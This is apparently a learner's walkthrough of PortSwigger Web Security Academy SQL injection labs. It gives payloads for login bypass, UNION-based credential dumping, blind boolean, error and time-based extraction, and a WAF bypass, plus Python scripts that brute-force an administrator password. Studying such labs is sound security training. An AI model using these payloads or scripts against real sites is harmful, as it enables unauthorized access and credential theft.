# SQL Injection — PortSwigger Web Security Academy

![sql-injection](images/overview/sql-injection.png)

﷽

## Concept

SQL injection (SQLi) is a vulnerability that occurs when an application places user input directly into a SQL query. Because the input becomes part of the query, an attacker can change what the query does — for example, bypass a filter, read data from other tables, or, in serious cases, modify or delete database data.

- **What it is / detection:** SQLi = user input concatenated into a query instead of bound as data. Probe with `'` (syntax error), `--` (comment out the rest), and `1=0` vs `1=1` (result flips).
- **UNION-based (visible):** append `UNION SELECT` to pull another table's rows into the page. Recon first: column count with `ORDER BY n`, then which column displays text.
- **Blind — conditional responses:** no data returned; a true/false condition changes page content (e.g. "Welcome back" appears/disappears) — boolean oracle; extract length, then characters.
- **Blind — conditional errors:** page content is identical either way, but a forced error (`1/0`) makes true → `500`, false → `200` — status-code oracle.
- **Visible error-based:** the error message itself echoes the value (`CAST(... AS int)` fails and prints it) — data leaks in error text, not just status code.
- **Blind — time delays:** content and status code are identical; a true condition triggers `pg_sleep`, false does not — elapsed-time oracle.
- **Blind — out-of-band:** no visible difference at all; the payload forces a DNS/HTTP lookup to an attacker server (Burp Collaborator).14.
- **Prevention:** parameterized queries / prepared statements everywhere; least-privilege DB account. Input filtering alone is not protection.

---

<details>
<summary>SQL injection vulnerability in WHERE clause allowing retrieval of hidden data</summary>

**What I did:**

1. Open the lab and intercept `GET /filter?category=Lifestyle`, send to Repeater.
2. `category=Lifestyle'` → `500 Internal Server Error`.
3. `category=Lifestyle'--` → `200 OK` (`--` comments out `AND released = 1`).
4. `category=Lifestyle'+OR+1=0--` → `200 OK`, only Lifestyle products.
5. `category=Lifestyle'+OR+1=1--` → `200 OK`, all products — lab solved.

**Why it worked:** input broke out of the string literal and became SQL logic; commenting out the `released` filter exposed hidden rows.

**Screenshots:**

![Open lab](images/retrieving-hidden-data/access.png)

![Intercept category parameter](images/retrieving-hidden-data/parameter-Lifestyles.png)

![Single quote causes 500 error](images/retrieving-hidden-data/01-error-single-quote.png)

![Comment out rest of query](images/retrieving-hidden-data/02-comment-out-rest.png)

![False condition OR 1=0](images/retrieving-hidden-data/03-or-1-0-false-condition.png)

![True condition OR 1=1 returns all products](images/retrieving-hidden-data/04-or-1-1-all-products.png)

![Lab solved](images/retrieving-hidden-data/05-solved.png)

</details>

<details>
<summary>SQL injection vulnerability allowing login bypass</summary>

**What I did:**

1. Intercept the login request and send it to Repeater.
2. `username=administrator'` → `500` error.
3. Forward with `username=administrator'--` — `--` comments out the password check.
4. Logged in as `administrator` — lab solved.

**Why it worked:** `--` commented out the password check, so matching only the username was enough to authenticate.

**Screenshots:**

![Open lab](images/login-bypass/access.png)

![My account page](images/login-bypass/go-my-account-and-login.png)

![Send login to Repeater](images/login-bypass/repeater.png)

![administrator' causes 500](images/login-bypass/error.png)

![Forward administrator'--](images/login-bypass/forward.png)

![Logged in as administrator](images/login-bypass/my-account-get-login-administrator.png)

</details>

<details>
<summary>SQL injection UNION attack, determining the number of columns returned by the query</summary>

**What I did:**

1. Send `category=Pets` to Repeater.
2. `category='` → error; `category='--` → `200`.
3. Column count: `ORDER BY 1/2/3` → `200`, `ORDER BY 4` → `500` (three columns).
4. `category=' UNION SELECT 1,2,3--` → `500`.
5. `category=' UNION SELECT NULL,NULL,NULL--` → `200` — lab solved.

**Why it worked:** `ORDER BY` past the last column errors; `NULL` placeholders count columns without type errors.

**Screenshots:**

![Not solved](images/union-column-count/access.png)

![Shop — Pets category search](images/union-column-count/go-to-search-parameter-Pets.png)

![Intercept Pets request](images/union-column-count/intercept.png)

![Single quote error](images/union-column-count/error.png)

![Comment with --](images/union-column-count/comments.png)

![ORDER BY 1 (200)](images/union-column-count/ORDER-BY-1.png)

![ORDER BY 2 (200)](images/union-column-count/ORDER-BY-2.png)

![ORDER BY 3 (200)](images/union-column-count/ORDER-BY-3.png)

![ORDER BY 4 (error)](images/union-column-count/Error-in-ORDER-BY-4.png)

![Three columns confirmed](images/union-column-count/ORDER-BY-give-a-detected-select-table-in-3.png)

![UNION SELECT with +NULL](images/union-column-count/add-+-repersentation.png)

![UNION SELECT NULL,NULL,NULL](images/union-column-count/change-NULL.png)

![UNION accepted (200)](images/union-column-count/success.png)

</details>

<details>
<summary>SQL injection UNION attack, finding a column containing text</summary>

**What I did:**

1. Send `category=Gifts` to Repeater.
2. `category=Gifts'--` → `200`.
3. `ORDER BY 4` → error (three columns).
4. `UNION SELECT NULL,'AAAA',NULL--` → `'AAAA'` reflected — lab solved.

**Why it worked:** only a text column can display arbitrary strings, so it is the column to aim stolen data at.

**Screenshots:**

![Not solved](images/union-text-column/access.png)

![Shop — Gifts category](images/union-text-column/Open-Gifts-parameter.png)

![Intercept and Repeater](images/union-text-column/intercept-and-repeater.png)

![Single quote error](images/union-text-column/error.png)

![Comment with --](images/union-text-column/comments.png)

![ORDER BY 1](images/union-text-column/ORDER-BY-1.png)

![ORDER BY 2](images/union-text-column/ORDER-BY-2.png)

![ORDER BY 3](images/union-text-column/ORDER-BY-3.png)

![ORDER BY 4 error](images/union-text-column/Error-in-ORDER-BY-4.png)

![UNION SELECT NULL,NULL,NULL](images/union-text-column/change-NULL.png)

!['AAAA' reflected](images/union-text-column/response-success.png)

</details>

<details>
<summary>SQL injection UNION attack, retrieving data from other tables</summary>

**What I did:**

1. Send `category=Gifts` to Repeater.
2. `category=Gifts'--` → `200`; `ORDER BY 3` → error (two columns).
3. `UNION SELECT NULL,NULL--` and `...UNION SELECT 'A','B'--` → `200`.
4. `UNION SELECT username,password from users--` → leaks credentials.
5. Log in as `administrator` — lab solved.

**Why it worked:** UNION appends rows from any table I name, in the column types the original query expects.

**Screenshots:**

![Not solved](images/union-retrieve-data/access.png)

![Shop — Gifts category](images/union-retrieve-data/Open-Gifts-parameter.png)

![Intercept and Repeater](images/union-retrieve-data/intercept-and-repeater.png)

![Single quote error](images/union-retrieve-data/error.png)

![Comment with --](images/union-retrieve-data/comments.png)

![ORDER BY 1](images/union-retrieve-data/ORDER-BY-1.png)

![ORDER BY 2](images/union-retrieve-data/ORDER-BY-2.png)

![ORDER BY 3 error](images/union-retrieve-data/error-in-ORDER-BY-3.png)

![UNION SELECT NULL,NULL](images/union-retrieve-data/change-NULL.png)

![UNION SELECT 'a','b'](images/union-retrieve-data/change-tables-input-string.png)

![UNION SELECT username,password](images/union-retrieve-data/statments-username-password.png)

![Open response](images/union-retrieve-data/open-respone.png)

![Copy response URL](images/union-retrieve-data/copy-paste-url.png)

![Leaked username,password](images/union-retrieve-data/leak.png)

![Login — administrator](images/union-retrieve-data/login.png)

![Lab solved](images/union-retrieve-data/success-login.png)

</details>

<details>
<summary>SQL injection UNION attack, retrieving multiple values in a single column</summary>

**What I did:**

1. Send `category=Pets` to Repeater.
2. `ORDER BY 3` → error (two columns).
3. `UNION SELECT NULL,'B'--` → `200` (second column holds text).
4. `UNION SELECT NULL,username||password from users--` → `200`.
5. Add separator: `UNION SELECT NULL,username||'_'||password from users--`.
6. Log in as `administrator` — lab solved.

**Why it worked:** string concatenation (`||`) packs several values into the one text column the page displays.

**Screenshots:**

![Not solved](images/union-multiple-values/access.png)

![Shop — Pets category](images/union-multiple-values/Open-Pets-parameter.png)

![Intercept and Repeater](images/union-multiple-values/intercept-and-repeater.png)

![Single quote error](images/union-multiple-values/error.png)

![Comment with --](images/union-multiple-values/comments.png)

![ORDER BY 1](images/union-multiple-values/ORDER-BY-1.png)

![ORDER BY 2](images/union-multiple-values/ORDER-BY-2.png)

![ORDER BY 3 error](images/union-multiple-values/error-in-ORDER-BY-3.png)

![UNION 'A','B' error](images/union-multiple-values/error-change-tables-input-string.png)

![UNION NULL,NULL](images/union-multiple-values/success-change-tables-input-null.png)

![UNION NULL,'B'](images/union-multiple-values/success-change-tables-input-string-b.png)

![String concatenation reference](images/union-multiple-values/portswigger-string-concatenation-reference.png)

![SQL concatenation syntax](images/union-multiple-values/opsgrep-string-concatenation-references.png)

![UNION username,password error](images/union-multiple-values/union-select-statments-error.png)

![Single | error](images/union-multiple-values/error-input-|-string-concatenation.png)

![|| concatenation works](images/union-multiple-values/success-spawn-users-password-input-||-string-concatenation.png)

![||| error](images/union-multiple-values/error-input-|||-string-concatenation.png)

![|||| error](images/union-multiple-values/error-input-||||-string-concatenation.png)

![||''|| works](images/union-multiple-values/success-spawn-users-password-input-||''||-string-concatenation.png)

![||'_'|| separator](images/union-multiple-values/success-spawn-users-password-input-||'_'||-string-concatenation.png)

![||'+'|| separator](images/union-multiple-values/success-spawn-users-password-input-||'+'||-string-concatenation.png)

![||'~'|| separator](images/union-multiple-values/success-spawn-users-password-input-||'~'||-string-concatenation.png)

![Login — administrator](images/union-multiple-values/login.png)

![Lab solved](images/union-multiple-values/success-login.png)

</details>

<details>
<summary>SQL injection attack, querying the database type and version on Oracle</summary>

**Status:** Solved

**Screenshots:** none yet (`images/sql-injection-attack-querying-the-database-type-and-version-on-oracle/`).

</details>

<details>
<summary>SQL injection attack, querying the database type and version on MySQL and Microsoft</summary>

**What I did:**

1. Send `category=Gifts` to Repeater.
2. `category=Gifts'--+` → `200`; `ORDER BY 3--+` → error (two columns).
3. `UNION SELECT NULL,NULL--+` → `200`.
4. `UNION SELECT @@version,'VULN'--+` → version string displayed — lab solved.

**Why it worked:** version functions are just expressions — returning one through the text column fingerprints the DBMS for later payloads.

**Screenshots:**

![Not solved](images/database-version/open.png)

![Shop — Gifts category](images/database-version/gift-parameter.png)

![HTTP history to Repeater](images/database-version/http-history-to-repeater.png)

![Single quote error](images/database-version/error.png)

![Comment error](images/database-version/error-comment.png)

![Comment --+ works](images/database-version/success-comment.png)

![ORDER BY 1](images/database-version/order-by-1.png)

![ORDER BY 2](images/database-version/order-by-2.png)

![ORDER BY 3 error](images/database-version/error-order-by-3.png)

![UNION SELECT NULL,NULL](images/database-version/give-union-select-null-null.png)

![UNION 'VULN','VULN'](images/database-version/input-string-vuln.png)

![Cheat sheet — database version queries](images/database-version/cheatsheet.png)

![UNION SELECT @@version](images/database-version/check-version.png)

</details>

<details>
<summary>SQL injection attack, listing the database contents on non-Oracle databases</summary>

**What I did:**

1. Send `category=Gifts` to Repeater; `ORDER BY 3--` → error (two columns).
2. `UNION SELECT table_name,NULL FROM information_schema.tables--` → finds `users_zywkdp`.
3. Column names are `username_ulybzn` and `password_vvuamg`.
4. `UNION SELECT username_ulybzn,password_vvuamg FROM users_zywkdp--`.
5. Log in as `administrator` — lab solved.

**Why it worked:** `information_schema` is standard catalog metadata — it tells me the real (randomized) names instead of guessing `users`.

**Screenshots:**

![Not solved](images/database-contents/open.png)

![Shop — Gifts with proxy](images/database-contents/params-gift-active-proxy.png)

![Send to Repeater](images/database-contents/send-repeater.png)

![Single quote error](images/database-contents/test-error.png)

![Comment --](images/database-contents/test-comment.png)

![ORDER BY 1](images/database-contents/test-order-by-1.png)

![ORDER BY 2](images/database-contents/test-order-by-2.png)

![ORDER BY 3 error](images/database-contents/error-order-by-3.png)

![UNION NULL,NULL](images/database-contents/test-union-null.png)

![UNION 'A','B'](images/database-contents/test-union-string.png)

![List information_schema.tables](images/database-contents/test-listing-tables.png)

![Find users table](images/database-contents/find-users-tables.png)

![Get credential columns](images/database-contents/success-get-credential-columns.png)

![Administrator credentials leaked](images/database-contents/success-get-credential-administrator.png)

![Verify credentials](images/database-contents/verify-credentials.png)

![Lab solved](images/database-contents/success-login-credentials.png)

</details>

<details>
<summary>SQL injection attack, listing the database contents on Oracle</summary>

**Status:** Solved

**Screenshots:** none yet (`images/sql-injection-attack-listing-the-database-contents-on-oracle/`).

</details>

<details>
<summary>Blind SQL injection with conditional responses</summary>

**What I did:**

1. Send a request with the `TrackingId` cookie to Repeater.
2. `TrackingId=...'` → "Welcome back" disappears.
3. `TrackingId=...'--+` → message returns.
4. `...AND (SELECT 'a' FROM users LIMIT 1)='a'--+` → confirms `users`.
5. Length: `...WHERE username='administrator' AND LENGTH(password)>19)='a'--+` (true), `>20` (false) → length 20.
6. Chars: `...AND (SELECT SUBSTRING(password,1,1)='a' FROM users WHERE username='administrator')='a'--+`.
7. Log in as `administrator` — lab solved.

**Why it worked:** the “Welcome back” message is a boolean oracle — true conditions keep it, false ones remove it, so data leaks one bit at a time.

**Code — Python (`blind-sql-injection-conditional-responses.py`):**

```python
import requests
import string

url = "https://0a10003803f349cf80be26a5007c00d1.web-security-academy.net/login"

tracking_id = "7Itm5DEgpF70MXu9"
session = "3mQEAdAHV0kDtdwEARtu43bCdwniet64"

chars = string.ascii_lowercase + string.digits
password = ""

for position in range(1, 31):
    for char in chars:
        cookies = {
            "TrackingId": f"{tracking_id}' AND (SELECT SUBSTRING(password,{position},1) FROM users WHERE username='administrator')='{char}'--",
            "session": session
        }

        response = requests.get(url, cookies=cookies)

        if "Welcome back!" in response.text:
            password += char
            print(f"[+] {position}: {char} -> {password}")
            break

print(f"\nPassword: {password}")
```

**Screenshots:**

![Not solved](images/blind-conditional-responses/open.png)

![Login page](images/blind-conditional-responses/go-my-login.png)

![Send TrackingId to Repeater](images/blind-conditional-responses/send-repeater.png)

![Normal TrackingId request](images/blind-conditional-responses/test-request-normal.png)

![Single quote hides Welcome back](images/blind-conditional-responses/test-single-quote-welcome-back.png)

![--+ restores Welcome back](images/blind-conditional-responses/test-comment.png)

![Verify users table](images/blind-conditional-responses/verify-users-table.png)

![LENGTH(password)>1](images/blind-conditional-responses/test-length-gt-1.png)

![LENGTH(password)>15](images/blind-conditional-responses/test-length-gt-15.png)

![LENGTH(password)>20 (false)](images/blind-conditional-responses/test-length-gt-20.png)

![LENGTH(password)>19](images/blind-conditional-responses/test-length-gt-19.png)

![SUBSTRING character extraction](images/blind-conditional-responses/test-substring-progress.png)

![Python script](images/blind-conditional-responses/python-script.png)

![Running extraction script](images/blind-conditional-responses/run-python-script.png)

![Login — administrator](images/blind-conditional-responses/login-administrator.png)

![Lab solved](images/blind-conditional-responses/solved.png)

</details>

<details>
<summary>Blind SQL injection with conditional errors</summary>

**What I did:**

1. Send the `TrackingId` request to Repeater.
2. Conditional error (Oracle): `TrackingId=...' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a'--` → `500`; `(1=2)` → `200`.
3. Length: `...CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE 'a' END ...='a'--`.
4. Chars: `...CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE 'a' END ...='a'--`.
5. Log in as `administrator` — lab solved.

**Why it worked:** when the page hides all content differences, a deliberate division-by-zero still turns the boolean answer into a visible status-code difference.

**Code — Python:**

`blind-sql-injection-conditional-errors-to-check-length-password.py` (password length):

```python
import requests

# Set the target URL
url = "https://0aef008f04667a9c83ee831e004800e8.web-security-academy.net/"

# Define session cookies
tracking_id = "cf0TIM6uE9oXtwj5"
session = "CN3T8AJ1GDQhTbXSNaVdhu020gESmoic"

# Detect password length
for length in range(1, 31):

    # Inject conditional error into TrackingId
    cookies = {
        "TrackingId": f"{tracking_id}' AND (SELECT CASE WHEN LENGTH(password) > {length} THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a'--",
        "session": session
    }

    # Send request and check HTTP response
    response = requests.get(url, cookies=cookies)

    # HTTP 500 indicates condition TRUE
    if response.status_code == 500:
        print(f"[+] Length > {length}: TRUE")

    # HTTP 200 indicates condition FALSE
    else:
        print(f"[+] Password length: {length}")
        break
```

`blind-sql-injection-conditional-errors.py` (character extraction):

```python
import requests
import string

# Set the target URL
url = "https://0aef008f04667a9c83ee831e004800e8.web-security-academy.net/"

# Define session cookies
tracking_id = "cf0TIM6uE9oXtwj5"
session = "CN3T8AJ1GDQhTbXSNaVdhu020gESmoic"

# Define possible password characters
chars = string.ascii_letters + string.digits
password = ""

# Extract password character by character
for position in range(1, 21):
    for char in chars:

        # Inject SUBSTR condition into TrackingId
        cookies = {
            "TrackingId": f"{tracking_id}' AND (SELECT CASE WHEN SUBSTR(password,{position},1)='{char}' THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a'--",
            "session": session
        }

        # Send request and check HTTP response
        response = requests.get(url, cookies=cookies)

        # HTTP 500 indicates matching character
        if response.status_code == 500:
            password += char
            print(f"[+] {position}: {char} -> {password}")
            break

# Print extracted password
print(f"\nPassword: {password}")
```

**Screenshots:**

![Not solved](images/blind-conditional-errors/01-access.png)

![Open the lab page](images/blind-conditional-errors/02-open-pages.png)

![Activate Burp proxy](images/blind-conditional-errors/03-activate-proxy.png)

![Send request to Repeater](images/blind-conditional-errors/04-send-request-to-repeater.png)

![Single quote](images/blind-conditional-errors/05-test-single-quote.png)

![SQL comment --](images/blind-conditional-errors/06-test-sql-comment.png)

![True condition (500)](images/blind-conditional-errors/07-test-true-condition.png)

![False condition (200)](images/blind-conditional-errors/08-test-false-condition.png)

![LENGTH(password)>1](images/blind-conditional-errors/09-password-length-greater-than-1.png)

![LENGTH(password)>100](images/blind-conditional-errors/10-password-length-greater-than-100.png)

![Password length result](images/blind-conditional-errors/11-password-length-result.png)

![Password length enumeration script](images/blind-conditional-errors/12-password-length-enumeration-script.png)

![SUBSTR character test](images/blind-conditional-errors/13-test-substring-password.png)

![Character enumeration script](images/blind-conditional-errors/14-password-character-enumeration-script.png)

![Administrator password extracted](images/blind-conditional-errors/15-administrator-password-extracted.png)

![Login — administrator](images/blind-conditional-errors/16-administrator-login.png)

![Lab solved](images/blind-conditional-errors/17-login-success.png)

</details>

<details>
<summary>Visible error-based SQL injection</summary>

**What I did:**

1. Send the `TrackingId` request to Repeater.
2. `TrackingId=...'` and `TrackingId=...--` to confirm.
3. `TrackingId=... ' AND CAST((SELECT 1) AS int)--`.
4. Username: `... ' AND 1=CAST((SELECT username FROM users) AS int)--`.
5. Password: `... ' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`.
6. Log in as `administrator` — lab solved.

**Why it worked:** invalid CAST makes the DBMS echo the value it failed to convert — the error message itself becomes the exfiltration channel.

**Screenshots:**

![Not solved](images/visible-error-based/01-access.png)

![Send TrackingId to Repeater](images/visible-error-based/02-send-to-repeater.png)

![Single quote](images/visible-error-based/03-single-quote.png)

![SQL comment --](images/visible-error-based/04-sql-comments.png)

![CAST integer (false)](images/visible-error-based/05-cast-integer-false.png)

![CAST integer (true)](images/visible-error-based/06-cast-integer-true.png)

![Clear cookie and retry](images/visible-error-based/10-clear-cookie-retry.png)

![Extract username](images/visible-error-based/07-extract-username.png)

![LIMIT 1 username](images/visible-error-based/08-limit-one-username.png)

![Extract password](images/visible-error-based/09-extract-password.png)

![Login — administrator](images/visible-error-based/11-administrator-login.png)

![Lab solved](images/visible-error-based/12-solved.png)

</details>

<details>
<summary>Blind SQL injection with time delays</summary>

**What I did:**

1. Send the `TrackingId` request to Repeater.
2. Delay: `TrackingId=...'||(SELECT pg_sleep(10))||'` → ~10 s.

**Why it worked:** when neither content nor status codes change, response time still encodes the boolean answer.

**Screenshots:**

![Not solved](images/blind-time-delays-with-information-retrieval/access.png)

![Capture request to Repeater](images/blind-time-delays-with-information-retrieval/capture-request-repeater.png)

![pg_sleep(10) time delay](images/blind-time-delays-with-information-retrieval/test-pg-sleep-time-delay.png)

</details>

<details>
<summary>Blind SQL injection with time delays and information retrieval</summary>

**What I did:**

1. Send the `TrackingId` request to Repeater.
2. Delay: `TrackingId=...'||(SELECT pg_sleep(10))||'` → ~10 s.
3. Conditional: `TrackingId=...'||CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--`.
4. Table/user: `...||(SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users)--`, then add `WHERE username='administrator'`.
5. Length: `...WHEN LENGTH(password)=20 THEN pg_sleep(10)...`.
6. Chars: `...WHEN SUBSTRING(password,1,1)='a' THEN pg_sleep(10)...`.
7. Log in as `administrator` — lab solved.

**Why it worked:** when neither content nor status codes change, response time still encodes the boolean answer.

**Code — Python (`blind-sql-injection-time-delays-retrieval-information.py`):**

```python
import requests
import string
import time

# Target and session
url = "https://0a7800c3041616da80c6216900aa0033.web-security-academy.net/"
tracking_id = "UUHgnp4idxP5HXuZ"
session = "lxguDCkoOTdbg9IixxExVJvwgCUFEWhH"

# Extraction settings
delay, threshold, max_length = 10, 9.5, 50
chars = string.ascii_lowercase + string.digits

http = requests.Session()
http.headers["User-Agent"] = "Mozilla/5.0"

password = ""

print("[*] Time-Based Blind SQLi")
print("[*] Extracting administrator password...\n")

# Extract password character by character
for pos in range(1, max_length + 1):
    for char in chars:

        # Test password character using pg_sleep()
        cookies = {
            "TrackingId": (
                f"{tracking_id}'||(SELECT CASE WHEN "
                f"SUBSTRING(password,{pos},1)='{char}' "
                f"THEN pg_sleep({delay}) ELSE pg_sleep(0) END "
                "FROM users WHERE username='administrator')--"
            ),
            "session": session
        }

        try:
            start = time.perf_counter()
            http.get(url, cookies=cookies, timeout=delay + 10)
            elapsed = time.perf_counter() - start

            if elapsed >= threshold:
                password += char
                print(f"[+] {pos:02}: {char} | {elapsed * 1000:.2f} ms")
                break

        except requests.RequestException:
            continue
    else:
        print(f"\n[!] Extraction stopped at position {pos}.")
        break

print(f"\n[+] Password: {password}")
```

**Screenshots:**

![Not solved](images/blind-time-delays-with-information-retrieval/access.png)

![Capture request to Repeater](images/blind-time-delays-with-information-retrieval/capture-request-repeater.png)

![pg_sleep(10) time delay](images/blind-time-delays-with-information-retrieval/test-pg-sleep-time-delay.png)

![False condition (fast)](images/blind-time-delays-with-information-retrieval/test-false-condition.png)

![True condition (delayed)](images/blind-time-delays-with-information-retrieval/test-true-condition.png)

![Verify users table](images/blind-time-delays-with-information-retrieval/identify-users-table.png)

![Verify zeroday username](images/blind-time-delays-with-information-retrieval/verify-zeroday-username.png)

![Verify administrator username](images/blind-time-delays-with-information-retrieval/verify-administrator-username.png)

![Password length = 1](images/blind-time-delays-with-information-retrieval/test-password-length-1.png)

![Password length = 10](images/blind-time-delays-with-information-retrieval/test-password-length-10.png)

![Confirm password length 20](images/blind-time-delays-with-information-retrieval/confirm-password-length-20.png)

![SUBSTRING character test](images/blind-time-delays-with-information-retrieval/test-password-character.png)

![Time-based extraction](images/blind-time-delays-with-information-retrieval/extract-password-python.png)

![Login — administrator](images/blind-time-delays-with-information-retrieval/administrator-login-page.png)

![Lab completed](images/blind-time-delays-with-information-retrieval/completed.png)

</details>

<details>
<summary>Blind SQL injection with out-of-band interaction</summary>

Status: Todo — requires Burp Collaborator (Burp Suite Professional).

**Screenshots:** none yet.

</details>

<details>
<summary>Blind SQL injection with out-of-band data exfiltration</summary>

Status: Todo — requires Burp Collaborator (Burp Suite Professional).

**Screenshots:** none yet.

</details>

<details>
<summary>SQL injection with filter bypass via XML encoding</summary>

**What I did:**

1. Capture the `POST /product/stock` request and send it to Repeater.
2. Plain SQLi is blocked by the WAF (`1; select pg_sleep(10)--`).
3. Hex-encode the XML entities of the payload (Hackvertor) to bypass the filter.
4. Encoded `ORDER BY 4--` → error; `UNION SELECT NULL--` → `200`.
5. Enumerate tables/columns via `information_schema` (hex-encoded).
6. `UNION SELECT username||'~'||password FROM users--` → extract credentials.
7. Log in as `administrator` — lab solved.

**Why it worked:** the WAF inspected the encoded form while the back-end decoded the XML entities first — filter and parser disagreed on the payload.

**Screenshots:**

![Not solved](images/xml-filter-bypass/open.png)

![Capture POST /product/stock](images/xml-filter-bypass/capture-xml-request-repeater.png)

![Plain SQLi blocked by WAF](images/xml-filter-bypass/sql-injection-waf-blocked.png)

![Hex entity encoding](images/xml-filter-bypass/hex-entities-encoding.png)

![Time-based test (encoded)](images/xml-filter-bypass/time-based-sqli-test.png)

![ORDER BY 1 (encoded)](images/xml-filter-bypass/order-by-1-column-test.png)

![ORDER BY 2 error](images/xml-filter-bypass/order-by-2-column-error.png)

![UNION SELECT NULL (encoded)](images/xml-filter-bypass/union-select-null-test.png)

![information_schema enumeration](images/xml-filter-bypass/information-schema-table-enumeration.png)

![Discover users table](images/xml-filter-bypass/users-table-discovery.png)

![Enumerate users columns](images/xml-filter-bypass/users-table-column-enumeration.png)

![Extract usernames and passwords](images/xml-filter-bypass/extract-usernames-passwords.png)

![Login — administrator](images/xml-filter-bypass/administrator-login.png)

![Lab solved](images/xml-filter-bypass/solved.png)

</details>
